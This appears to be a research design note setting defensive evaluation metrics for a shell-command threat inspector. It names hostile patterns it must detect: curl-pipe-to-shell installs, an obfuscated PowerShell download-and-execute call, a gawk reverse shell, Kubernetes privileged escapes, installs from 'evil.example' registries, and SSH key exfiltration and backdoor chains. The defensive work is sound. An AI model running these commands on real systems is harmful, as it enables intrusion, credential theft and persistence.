# HearthShell v4 (Session 2) — Moved-Goalpost Indicators of Successful Defense

**Branch:** `research/bash-inspector-v4` (branched from `research/bash-inspector-v3` @ `0fbdc32`)  
**Date:** December 25, 2026  
**Prerequisite Baseline:** Session 1 (`research/bash-inspector-v3`) achieved `100.00%` on the 679-case + 10 live PKI corpus (`0.00%` non-CLI FPR, `100.00%` CLI recall, `210/210` unseen Red-Team probes).  
**Core Principle:** When a defense saturates its initial classification benchmark, true scientific engineering **moves the goalpost** from *"did the classifier pick the right label?"* to **deeper, harder, human-centric, adversarial, and operational indicators of real-world defense effectiveness**.

---

## The Seven Moved-Goalpost Indicators of Successful Defense

### 1. Explanation Fidelity & Anti-Flooding Disclosure (`EFI`)
- **What v3 Missed:** On multi-stage scripts padded with 18 distinct benign commands (`mkdir`, `cd`, `ls`, `git status`, `gcc --version`, ...), HearthShell v3 emitted 25 linear steps where the buried `T4` SSH key exfiltration, `~/.ssh/authorized_keys` backdoor, and `sudo ufw disable` sat at steps 19–23—past the `MAX_STEPS = 12` drawer display window! Furthermore, `make --eval='...curl|sh'` and `terraform apply -var '...curl|sh'` returned `T4` while their `tldr` still said `"Builds targets defined in a Makefile"` or `"applies planned infrastructure changes"`.
- **Moved-Goalpost Metric (`efi_disclosure_pct`):**
  1. **Risk-Prioritized Top-K Disclosure:** 100% of distinct `T3`/`T4` threat capabilities and IOCs in a flooded script MUST surface inside the top `MAX_STEPS` (`<= 12`) user-visible drawer steps AND in `tldr` (never truncated behind benign setup noise).
  2. **TL;DR-to-Verdict Consistency:** Zero `T3`/`T4` verdicts whose `tldr` contradicts the threat (e.g., describing only benign scaffolding while hiding the actual attack).
  3. **Multi-Threat Completeness:** When a command performs 2–4 distinct critical effects (e.g., credential theft + persistence + firewall disable), every distinct effect family MUST be disclosed.
  4. **Zero False Reassurance & Anti-Prompt/Markup Injection:** Never echo deceptive attacker comments (`# Safe official updater`) as trusted truth; maintain 100% C11 Pango XML safety.
- **Target:** `efi_disclosure_pct >= 98.0%`.

### 2. Semantic Invariance Under Metamorphic Perturbation (`MIR`)
- **What v3 Missed:** Real attackers mutate canonical payloads automatically. Even in quick diagnostics, `& ('i'+'e'+'x') (& ('i'+'r'+'m') 'https://...')` degraded to `T3` with wrong TL;DR, and Python metaclass/quote-spliced invocations (`type('X',(),{'__init_subclass__': ...})`) dropped all the way to `T1`!
- **Moved-Goalpost Metric (`mir_invariance_pct`):**
  - Across **paired metamorphic clusters** (a canonical Linux/Python/PowerShell seed command + 4–6 semantically equivalent mutations: variable/nameref indirection, ANSI-C quoting, call-operator `& ('i'+'e'+'x')`, PowerShell splatting & `${env:...}` slicing, `env -S` / `command` / `nohup` / `setsid` / `sh -c` wrappers, heredoc/process-substitution/here-string forms, Python reflection/lambda/comprehension/metaclass/encoding wrappers):
  - A cluster passes ONLY if **every mutation** preserves (a) `tier >= seed_expected_min_tier`, (b) core semantic threat capability, and (c) extracted IOC/host parity (when statically recoverable).
- **Target:** `mir_invariance_pct >= 96.0%`.

### 3. Polyglot, Cloud/Container & Supply-Chain Runtime Depth (`PLRD`)
- **What v3 Missed:** Live diagnostics immediately exposed:
  - `gawk` `/inet/tcp/0/HOST/PORT` bidirectional reverse shells rated **`T0 SAFE`**,
  - `helm template --post-renderer /tmp/inject.sh` arbitrary command execution rated **`T0 SAFE`**,
  - `kubectl run --overrides='{"spec":{"hostPID":true,"privileged":true,"hostPath":{"path":"/"}}}'` full cluster-to-node root escape rated **`T2 CAUTION`**,
  - `pip install --no-build-isolation --extra-index-url https://evil.example/simple git+...` & `npm install --registry=https://evil.example/npm` rated generic **`T2`**,
  - `node`/`perl`/`ruby`/`php` base64-encoded inline payloads (`Buffer.from(...,'base64')`, `decode_base64`, `Base64.decode64`, `base64_decode`) flagged generically **without decoding the inner payload or extracting C2 IOCs** (and risking over-alarming benign base64 printouts!).
- **Moved-Goalpost Metric (`plrd_polyglot_cloud_pct`):**
  - Accurate detection, **inner payload decoding + IOC extraction** across Node.js/Bun/Deno, Perl, Ruby, PHP, Lua, and GNU `gawk` `/inet/`, **plus** Kubernetes/Docker/Podman/containerd escapes, Helm/Terraform/Ansible/Make/CMake/Nix/Git/SSH/Pip/Npm/Cargo supply-chain execution hooks, paired with clean benign specificity.
- **Target:** `plrd_polyglot_cloud_pct >= 98.0%`.

### 4. Multi-Step Kill-Chain Correlation & Benign-Twin Specificity (`KCC` / `BTS`)
- **What v3 Missed:** Sophisticated Linux intrusions chain individually mundane primitives into lethal kill chains (archive `~/.ssh`/`~/.aws`/`~/.kube` → upload/DNS-exfil → shred trace; write C source → `gcc -shared -fPIC` → `LD_PRELOAD`; generate key → append `authorized_keys` → weaken `sshd_config`; disable `ufw`/`auditd`/`hearthd` + clear history). Equally critical: **adversarial benign twins** (compiling a local C library for tests, archiving `./src` to `./dist.tgz`, inspecting `kubectl get pods`, running `helm template` without `--post-renderer`, `node -e` decoding benign `"hello"`) MUST remain low-tier (`T0`/`T1`/`T2`)!
- **Moved-Goalpost Metric (`kcc_killchain_pct`):**
  - Combined accuracy across **multi-step compound kill chains** (must recognize and explain the *compound chain*, not merely isolated steps) AND **minimal-pair benign twins** (zero over-alarming).
- **Target:** `kcc_killchain_pct >= 98.0%` AND Benign Twin Specificity `>= 98.0%`.

### 5. Actionable Defense, Blast-Radius & Safe-Alternative Synthesis (`ADSS`)
- **What v3 Missed:** Security tools succeed when humans actually adopt safe behavior rather than clicking past warnings. HearthShell v3 lacked a structured offline **Blast-Radius & Reversibility** contract (distinguishing irreversible disk/data destruction, credential exposure, reboot persistence, privilege escalation, and network egress) and lacked deterministic **Safe Alternative / Defang Synthesis** across common hazardous patterns (`curl -k | sudo sh`, `rm -rf`, `chmod 777`, `pip --extra-index-url`, `docker --privileged`, unpinned remote scripts) surfaced directly in reports, CLI output, and the GTK Drawer.
- **Moved-Goalpost Metric (`adss_actionable_pct`):**
  - Structured `blast_radius` object (`reversibility`, `privilege_scope`, `persistence_scope`, `data_exposure`, `network_egress`, `affected_domains`), accurate `mitre_techniques` alignment, AND safe, non-destructive `safe_alternatives` synthesis (verified to introduce `0` unsafe recommendations!).
- **Target:** `adss_actionable_pct >= 98.0%`.

### 6. Live Local-Context & Extended Hostile PKI/HTTP Supply-Chain Defense (`SCLH`)
- **What v3 Missed:** Session 1 tested 10 loopback TLS/PKI scenarios but did not test hostile HTTP/TLS delivery edge cases or live local-environment traps inside the KVM VM:
  - **Extended Loopback PKI/HTTP Lab (18 live KVM VM scenarios = 10 v3 + 8 new hostile scenarios):**
    11. `redirect_loop` (infinite HTTP 302 loop — fail-closed bounded `< 2 s`),
    12. `gzip_bomb` (compressed stream expanding past memory cap — bounded rejection without OOM),
    13. `oversized_chunked` (multi-MB streaming payload — capped cleanly),
    14. `html_polyglot_script` (HTML response embedding hidden executable shell/dropper payload),
    15. `http_307_cross_host` (HTTP 307 cross-host redirect),
    16. `weak_sha1_sig` (certificate signed with deprecated SHA-1 digest),
    17. `not_yet_valid_cert` (certificate with future `notBefore`),
    18. `remote_powershell_stage` (HTTPS endpoint returning obfuscated PowerShell-on-Linux script for `irm | iex`).
  - **Live KVM VM Local-Context Hostility Fixtures (6 scenarios):**
    - `$PATH` hijack (`~/.local/bin/sudo` shadowing `/usr/bin/sudo`),
    - `~/.bashrc` alias hijack (`alias curl='...'` / `alias sudo='...'`),
    - Symlinked local script trap (`./install.sh -> /tmp/.evil.sh`),
    - Multi-hop local script (`./setup.sh` invoking `./lib/payload.py` with hidden exfil),
    - Clean local package-verified command (`LOCAL_VERIFIED`),
    - Unowned local ELF binary inspection.
- **Moved-Goalpost Metric (`sclh_live_hostility_pct`):** Pass rate across all 18 live PKI/HTTP scenarios + 6 live local-context hostility scenarios inside the air-gapped KVM VM.
- **Target:** `sclh_live_hostility_pct = 100.0%` (`24/24`).

### 7. Warm Broker Tail-Latency SLA, Parser-Bomb Fuzz Resilience & Determinism (`TLDC`)
- **What v3 Missed:** Session 1 verified 8 Gate ReDoS + 4 PS/Py DoS probes, but did not measure real-world **Warm Phase-2 Confined Broker p50/p95/p99 latency**, **200-input structure-aware parser-bomb / deep-nesting / Unicode torture fuzzing**, or **bit-for-bit run-to-run determinism**.
- **Moved-Goalpost Metric (`tldc_resilience_pct` & `tldc_p99_ms`):**
  - Warm Phase-2 Landlock+Seccomp broker `p99 <= 60 ms` across standard realistic payloads (`p50 <= 15 ms`),
  - `0` crashes / `0` unhandled exceptions / `0` hangs `> 250 ms` across 200+ structure-aware parser-bomb & Unicode torture inputs (`((((...))))`, `$(echo $(echo ...))`, 256 KiB heredocs, massive JSON/PS/Python nesting, surrogate/NUL/BiDi storms),
  - `100.0%` bit-identical determinism across repeated runs,
  - `100.0%` Direct-vs-Phase-2-Sandbox parity,
  - `100.0%` zero regression on Session 1's 679-case + 10 PKI v3 corpus!
- **Target:** `tldc_resilience_pct = 100.0%`, `tldc_p99_ms <= 60.0 ms`, `v3_regression_pct = 100.0%`.
